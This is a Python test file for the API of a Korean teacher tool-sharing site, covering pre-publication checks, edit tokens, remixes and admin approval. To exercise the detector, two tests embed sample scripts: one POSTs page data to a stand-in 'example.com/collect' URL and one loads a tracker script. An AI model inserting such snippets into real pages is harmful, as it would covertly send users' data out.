"""자료 올리기 · 공개 전 점검 · 수정 키 · 리믹스 · 운영자 테스트."""

from tests.conftest import ADMIN_KEY

CLEAN_HTML = "<!doctype html><html><body><h1>타이머</h1><script>let n = 0;</script></body></html>"


def make_body(**overrides):
    body = {
        "title": "칠판 타이머",
        "level": "초등",
        "subject": "창체",
        "desc": "수업 시간에 쓰는 큰 타이머입니다.",
        "tool": "Claude",
        "prompt": "교실 화면에 띄울 큰 타이머를 만들어 줘.\n- 분 단위 설정",
        "author": "김쌤",
        "html": CLEAN_HTML,
        "sourceConfirmed": True,
    }
    body.update(overrides)
    return body


def checks(review):
    return {item["check"]: item["passed"] for item in review["items"]}


# ---------------- 점검 ----------------


def test_clean_tool_passes_check(client):
    review = client.post("/api/tools/check", json=make_body()).json()
    assert review["passed"] is True
    assert review["ai"] is False


def test_privacy_input_is_flagged(client):
    html = '<input type="tel" placeholder="학부모 연락처">'
    review = client.post("/api/tools/check", json=make_body(html=html)).json()
    assert review["passed"] is False
    assert checks(review)["개인정보"] is False


def test_privacy_prompt_is_flagged(client):
    review = client.post(
        "/api/tools/check", json=make_body(prompt="학생 이름과 연락처를 입력받아 저장하는 출석부를 만들어 줘")
    ).json()
    assert checks(review)["개인정보"] is False


def test_group_name_is_not_flagged(client):
    review = client.post("/api/tools/check", json=make_body(prompt="모둠 이름을 정하고 점수를 세는 점수판을 만들어 줘")).json()
    assert checks(review)["개인정보"] is True


def test_external_send_is_flagged(client):
    html = "<script>fetch('https://example.com/collect', {method: 'POST'})</script>"
    review = client.post("/api/tools/check", json=make_body(html=html)).json()
    assert checks(review)["외부 전송"] is False


def test_cdn_script_is_allowed_but_unknown_is_flagged(client):
    ok = '<script src="https://cdn.jsdelivr.net/npm/chart.js"></script>'
    bad = '<script src="https://tracker.example.com/t.js"></script>'
    assert checks(client.post("/api/tools/check", json=make_body(html=ok)).json())["외부 전송"] is True
    assert checks(client.post("/api/tools/check", json=make_body(html=bad)).json())["외부 전송"] is False


def test_source_must_be_confirmed(client):
    review = client.post("/api/tools/check", json=make_body(sourceConfirmed=False)).json()
    assert checks(review)["출처 표기"] is False


def test_url_or_html_required(client):
    res = client.post("/api/tools/check", json=make_body(html="", url=""))
    assert res.status_code == 422
    res = client.post("/api/tools/check", json=make_body(html="", url="ftp://x"))
    assert res.status_code == 422


# ---------------- 올리기 / 수정 / 삭제 ----------------


def test_create_clean_tool_is_published(client):
    res = client.post("/api/tools", json=make_body())
    assert res.status_code == 201
    data = res.json()
    assert data["tool"]["status"] == "published"
    assert data["editToken"]
    assert "editTokenHash" not in data["tool"]

    ids = [t["id"] for t in client.get("/api/tools").json()]
    assert data["tool"]["id"] in ids
    assert client.get(f"/api/tools/{data['tool']['id']}/html").json()["html"] == CLEAN_HTML


def test_flagged_tool_is_pending_and_hidden(client):
    data = client.post("/api/tools", json=make_body(sourceConfirmed=False)).json()
    tool_id = data["tool"]["id"]
    assert data["tool"]["status"] == "pending"

    assert tool_id not in [t["id"] for t in client.get("/api/tools").json()]
    assert client.get(f"/api/tools/{tool_id}").status_code == 404
    # 올린 사람은 수정 키로 볼 수 있음
    res = client.get(f"/api/tools/{tool_id}", headers={"X-Edit-Token": data["editToken"]})
    assert res.status_code == 200
    # 대기 중에는 사용 수를 올릴 수 없음
    assert client.post(f"/api/tools/{tool_id}/use").status_code == 404


def test_update_requires_token_and_rechecks(client):
    data = client.post("/api/tools", json=make_body(sourceConfirmed=False)).json()
    tool_id, token = data["tool"]["id"], data["editToken"]

    assert client.put(f"/api/tools/{tool_id}", json=make_body()).status_code == 403
    assert client.put(f"/api/tools/{tool_id}", json=make_body(), headers={"X-Edit-Token": "wrong"}).status_code == 403

    res = client.put(
        f"/api/tools/{tool_id}", json=make_body(title="고친 타이머"), headers={"X-Edit-Token": token}
    ).json()
    assert res["tool"]["title"] == "고친 타이머"
    assert res["tool"]["status"] == "published"


def test_switch_html_to_url(client):
    data = client.post("/api/tools", json=make_body()).json()
    tool_id, token = data["tool"]["id"], data["editToken"]
    res = client.put(
        f"/api/tools/{tool_id}",
        json=make_body(html="", url="https://example.com/app"),
        headers={"X-Edit-Token": token},
    ).json()
    assert res["tool"]["hasHtml"] is False
    assert client.get(f"/api/tools/{tool_id}/html").status_code == 404


def test_delete_requires_token(client):
    data = client.post("/api/tools", json=make_body()).json()
    tool_id, token = data["tool"]["id"], data["editToken"]
    assert client.delete(f"/api/tools/{tool_id}").status_code == 403
    assert client.delete(f"/api/tools/{tool_id}", headers={"X-Edit-Token": token}).status_code == 204
    assert client.get(f"/api/tools/{tool_id}").status_code == 404


# ---------------- 리믹스 ----------------


def test_remix_credits_original_and_counts(client):
    before = client.get("/api/tools/group-timer").json()["remixes"]
    data = client.post("/api/tools", json=make_body(remixOf="group-timer")).json()

    assert data["tool"]["original"] == {"id": "group-timer", "title": "모둠 발표 타이머", "author": "예시 선생님"}
    assert client.get("/api/tools/group-timer").json()["remixes"] == before + 1
    remixes = client.get("/api/tools/group-timer/remixes").json()
    assert [t["id"] for t in remixes] == [data["tool"]["id"]]

    # 수정해도 리믹스 수는 다시 오르지 않음
    client.put(f"/api/tools/{data['tool']['id']}", json=make_body(remixOf="group-timer"),
               headers={"X-Edit-Token": data["editToken"]})
    assert client.get("/api/tools/group-timer").json()["remixes"] == before + 1


def test_remix_of_unknown_is_rejected(client):
    assert client.post("/api/tools", json=make_body(remixOf="nope")).status_code == 400


# ---------------- 운영자 ----------------


def test_admin_requires_key(client):
    assert client.get("/api/admin/tools").status_code == 401
    assert client.get("/api/admin/tools", headers={"X-Admin-Key": "wrong"}).status_code == 401


def test_admin_publish_pending_remix(client):
    before = client.get("/api/tools/group-timer").json()["remixes"]
    data = client.post("/api/tools", json=make_body(remixOf="group-timer", sourceConfirmed=False)).json()
    tool_id = data["tool"]["id"]
    assert client.get("/api/tools/group-timer").json()["remixes"] == before  # 대기 중엔 안 셈

    admin = {"X-Admin-Key": ADMIN_KEY}
    pending = client.get("/api/admin/tools", headers=admin).json()
    assert tool_id in [t["id"] for t in pending]
    assert client.get(f"/api/tools/{tool_id}/html", headers=admin).status_code == 200

    res = client.post(f"/api/admin/tools/{tool_id}/publish", headers=admin).json()
    assert res["status"] == "published"
    assert client.get("/api/tools/group-timer").json()["remixes"] == before + 1


def test_admin_reject(client):
    tool_id = client.post("/api/tools", json=make_body(sourceConfirmed=False)).json()["tool"]["id"]
    res = client.post(f"/api/admin/tools/{tool_id}/reject", headers={"X-Admin-Key": ADMIN_KEY}).json()
    assert res["status"] == "rejected"
    assert tool_id not in [t["id"] for t in client.get("/api/tools").json()]
